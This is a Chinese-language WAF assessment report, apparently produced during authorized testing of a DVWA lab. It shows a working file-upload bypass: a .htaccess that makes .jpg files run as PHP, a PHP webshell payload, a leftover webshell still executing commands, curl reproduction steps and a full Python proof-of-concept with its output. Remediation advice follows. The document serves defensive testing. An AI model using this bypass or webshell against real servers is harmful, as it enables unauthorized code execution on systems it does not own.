# DVWA 文件上传 WAF 评估报告（当前状态）

## 1. 目标与授权

- 目标：`http://192.168.123.172/dvwa/vulnerabilities/upload/`
- 授权引用：目标与 WAF 均属用户自有，聊天中明确授权测试；范围仅限该主机该路径
- 测试时间：2026-12-11
- 测试环境：DVWA，前置 Pingora AI WAF，`security=low`
- 登录凭据：`admin / password`（用户提供）
- 说明：DVWA 上传页本身按设计存在任意文件上传；本报告只记录 **WAF 当前仍未拦住的问题**。

## 2. 结论

当前 WAF 仍可被以下方式绕过并取得命令执行：

1. **`.htaccess` 上传未被拦截**：上传 `AddType application/x-httpd-php .jpg` 后，`.jpg` 会被当作 PHP 执行。
2. **上传内容不检查**：含 `<?php ... ?>` 的 `.jpg` 可正常上传。
3. 两者组合后，访问 `pocimg*.jpg` 即执行代码，返回 `HTACCESS_OK_...`。
4. **历史 webshell 仍然有效**：之前上传的 `wsh.php?c=whoami` 仍返回 `himobrine\lenovo`。
5. **误拦**：正常的 `security.php` 设置请求（`security=low`）被 WAF 403。

## 3. 环境与登录

| 项 | 值 |
| --- | --- |
| Web | Apache 2.4.23 (Win32) / PHP 5.4.45 |
| 应用 | DVWA，`security=low` |
| WAF | Pingora，AI 检测；拦截页 `403 Request blocked by WAF.` |
| 系统 | Windows，主机名 `HIMOBRINE` |

登录：GET `/dvwa/login.php` 取 `user_token` → POST `username=admin&password=password&Login=Login&user_token=...`。

> 当前 `security.php` 的 POST（设置 `security=low`）会被 WAF 403，因此 PoC 直接设置 `security=low` Cookie，效果相同。

上传表单字段：`uploaded`、`Upload=Upload`。

## 4. 仍存在的问题

### 4.1 `.htaccess` 上传 → 图片马执行

| 步骤 | 请求 | 结果 |
| --- | --- | --- |
| 1 | 上传 `.htaccess`（`AddType application/x-httpd-php .jpg`） | 200 `succesfully uploaded` |
| 2 | 上传 `pocimgxxxxx.jpg`（内容 `<?php echo "HTACCESS_OK_".php_uname(); ?>`） | 200 `succesfully uploaded` |
| 3 | 访问 `/dvwa/hackable/uploads/pocimgxxxxx.jpg` | 200 `HTACCESS_OK_Windows NT HIMOBRINE 6.2 build 9200 ... i586` |

`.htaccess` 未被 WAF 识别/拦截，上传目录又允许 `.htaccess` 生效，导致 `.jpg` 被当作 PHP 解析。

### 4.2 上传内容不检查

- 含 `<?php system($_GET['c']); ?>` 的 `.jpg` 上传成功。
- 含 PHP 代码的 `.txt` 同样上传成功。
- WAF 仅按扩展名判断（且只覆盖部分扩展名），不检查 multipart 文件内容。

### 4.3 历史 webshell 仍然有效

之前上传的木马未被清理，当前仍可直接执行：

```text
GET /dvwa/hackable/uploads/wsh.php?c=whoami
-> 200 himobrine\lenovo
```

同一目录下 `poc_shell.php`、`poc_trail.php`、`f2.jpg`、`f_probe.jpg` 等也仍然可执行/可访问。

### 4.4 误拦正常功能

```http
POST /dvwa/security.php
security=low&seclev_submit=Submit&user_token=...
-> 403 Request blocked by WAF
```

正常设置安全等级被当成攻击拦截，说明规则存在误判；攻击者可直接改 `security` Cookie 绕过该问题。

## 5. 复现

```bash
# 1) 登录
curl -s -c dvwa.jar "http://192.168.123.172/dvwa/login.php" -o login.html
TOKEN=$(grep -o "name='user_token' value='[a-f0-9]*'" login.html | sed "s/.*value='//;s/'//")
curl -s -b dvwa.jar -c dvwa.jar \
  --data-urlencode "username=admin" --data-urlencode "password=password" \
  --data-urlencode "Login=Login" --data-urlencode "user_token=$TOKEN" \
  "http://192.168.123.172/dvwa/login.php"

# 2) 上传 .htaccess，使 .jpg 按 PHP 解析
cat > .htaccess <<'EOF'
AddType application/x-httpd-php .jpg
EOF
curl -s -b dvwa.jar -c dvwa.jar \
  -F "uploaded=@.htaccess;filename=.htaccess;type=text/plain" -F "Upload=Upload" \
  "http://192.168.123.172/dvwa/vulnerabilities/upload/"

# 3) 上传图片马
printf '<?php echo "HTACCESS_OK_".php_uname(); ?>' > pocimg.jpg
curl -s -b dvwa.jar -c dvwa.jar \
  -F "uploaded=@pocimg.jpg;type=image/jpeg" -F "Upload=Upload" \
  "http://192.168.123.172/dvwa/vulnerabilities/upload/"

# 4) 执行
curl -s "http://192.168.123.172/dvwa/hackable/uploads/pocimg.jpg"
```

注意：Cookie 中需带 `security=low`（可用 `-b "security=low"` 或登录后的 Cookie）。

## 6. 修复建议

1. **拦截配置文件上传**：`.htaccess`、`.user.ini`、`web.config` 等一律禁止。
2. **检查文件内容**：解析 multipart 内容，检测 `<?php`、`<%`、`<script` 等可执行特征，而不只看扩展名。
3. **上传目录禁止解析**：Apache 设置 `AllowOverride None`，并关闭上传目录的脚本执行（`php_flag engine off` / `RemoveHandler`）。
4. **扩展名白名单 + 重命名 + 存 Web 根目录外**：只允许固定图片扩展名，随机重命名，避免双扩展名/大小写/尾点绕过。
5. **清理历史文件**：删除 `wsh.php`、`poc_shell.php`、`poc_trail.php`、`f2.jpg`、`f_probe.jpg`、`.htaccess` 等测试残留。
6. **修正误拦**：`security.php` 的正常设置请求不应被 403。

## 7. 证据与脚本

| 文件 | 内容 |
| --- | --- |
| `report/dvwa_upload_htaccess_poc.py` | `.htaccess` + 图片马上传/执行 PoC（附录 A） |
| `report/dvwa_upload_htaccess_output.txt` | 脚本运行结果（附录 B） |
| `report/dvwa_upload_retest_evidence.txt` | 本轮上传矩阵、旧 webshell、exec 对照 |
| `report/report.md` | 本报告 |
| `report/report_dvwa_upload_v1.md` | 上一版上传报告（归档） |
| `report/report_dvwa_exec.md` | 命令注入报告（归档） |

---

## 附录 A：PoC 脚本 `dvwa_upload_htaccess_poc.py`

```python
#!/usr/bin/env python3
"""DVWA upload WAF bypass: .htaccess + PHP-in-JPG (security=low).

Direct .php uploads are blocked by the WAF on this instance, but:
  1) uploading .htaccess (AddType application/x-httpd-php .jpg) is allowed;
  2) uploading a .jpg that contains PHP code is allowed;
  3) the .jpg is then executed as PHP.

Outputs: report/dvwa_upload_htaccess_output.txt
"""
import http.cookiejar
import random
import re
import urllib.error
import urllib.parse
import urllib.request

BASE = "http://192.168.123.172"
OUT = "/root/Desktop/baji/report/dvwa_upload_htaccess_output.txt"

cj = http.cookiejar.CookieJar()
opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))
opener.addheaders = [("User-Agent", "Mozilla/5.0")]


def get(url):
    try:
        with opener.open(url, timeout=25) as r:
            return r.status, r.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()


def post_form(url, data):
    body = urllib.parse.urlencode(data).encode()
    req = urllib.request.Request(url, data=body)
    try:
        with opener.open(req, timeout=25) as r:
            return r.status, r.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()


def post_file(url, filename, content, ctype="application/octet-stream"):
    boundary = "----dvwaHtaccessBoundary5a2f"
    body = b"".join([
        f"--{boundary}\r\n".encode(),
        f'Content-Disposition: form-data; name="uploaded"; filename="{filename}"\r\n'.encode(),
        f"Content-Type: {ctype}\r\n\r\n".encode(),
        content,
        b"\r\n",
        f"--{boundary}\r\n".encode(),
        b'Content-Disposition: form-data; name="Upload"\r\n\r\nUpload\r\n',
        f"--{boundary}--\r\n".encode(),
    ])
    req = urllib.request.Request(url, data=body, headers={
        "Content-Type": f"multipart/form-data; boundary={boundary}",
    })
    try:
        with opener.open(req, timeout=25) as r:
            return r.status, r.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()


def token_of(html: bytes) -> str:
    m = re.search(rb"name='user_token' value='([a-f0-9]+)'", html)
    if not m:
        raise RuntimeError("user_token not found")
    return m.group(1).decode()


def main():
    lines = []

    # login + security=low
    _, html = get(BASE + "/dvwa/login.php")
    post_form(BASE + "/dvwa/login.php", {
        "username": "admin", "password": "password",
        "Login": "Login", "user_token": token_of(html),
    })
    # set security=low directly via cookie (the security.php POST is WAF-blocked)
    cookie = http.cookiejar.Cookie(
        version=0, name="security", value="low", port=None, port_specified=False,
        domain="192.168.123.172", domain_specified=True, domain_initial_dot=False,
        path="/", path_specified=True, secure=False, expires=None, discard=True,
        comment=None, comment_url=None, rest={}, rfc2109=False,
    )
    cj.set_cookie(cookie)

    up = BASE + "/dvwa/vulnerabilities/upload/"
    base = BASE + "/dvwa/hackable/uploads/"

    # 1) allow .jpg to be parsed as PHP
    st, body = post_file(up, ".htaccess",
                         b"AddType application/x-httpd-php .jpg\n", "text/plain")
    ok = b"succesfully uploaded" in body or b"successfully uploaded" in body
    lines.append(f"upload .htaccess        HTTP {st} {'OK' if ok else 'FAIL/EXISTS (continuing)'}")
    if b"Request blocked" in body:
        lines[-1] += " WAF-BLOCKED"

    # 2) PHP inside a .jpg (unique name to avoid collisions)
    img = "pocimg" + "".join(random.choices("abcdefghijklmnopqrstuvwxyz", k=5)) + ".jpg"
    st, body = post_file(up, img,
                         b'<?php echo "HTACCESS_OK_".php_uname(); ?>', "image/jpeg")
    ok = b"succesfully uploaded" in body or b"successfully uploaded" in body
    lines.append(f"upload {img:20} HTTP {st} {'OK' if ok else 'FAIL'}")
    if b"Request blocked" in body:
        lines[-1] += " WAF-BLOCKED"

    # 3) execute .jpg as PHP
    st, body = get(base + img)
    lines.append(f"exec   {img:20} HTTP {st} {body.decode('utf-8', 'replace')[:120]}")

    # 4) previously uploaded webshell (persistence)
    st, body = get(base + "wsh.php?c=whoami")
    lines.append(f"exec   wsh.php?c=whoami HTTP {st} {body.decode('utf-8', 'replace')[:120]}")

    for line in lines:
        print(line)
    with open(OUT, "w") as fh:
        fh.write("# DVWA .htaccess upload bypass\n\n" + "\n".join(lines) + "\n")
    print("\nwritten:", OUT)


if __name__ == "__main__":
    main()
```

## 附录 B：脚本运行结果

```text
upload .htaccess        HTTP 200 OK
upload pocimgawrlg.jpg      HTTP 200 OK
exec   pocimgawrlg.jpg      HTTP 200 HTACCESS_OK_Windows NT HIMOBRINE 6.2 build 9200 (Windows 8 Home Premium Edition) i586
exec   wsh.php?c=whoami HTTP 200 himobrine\lenovo
```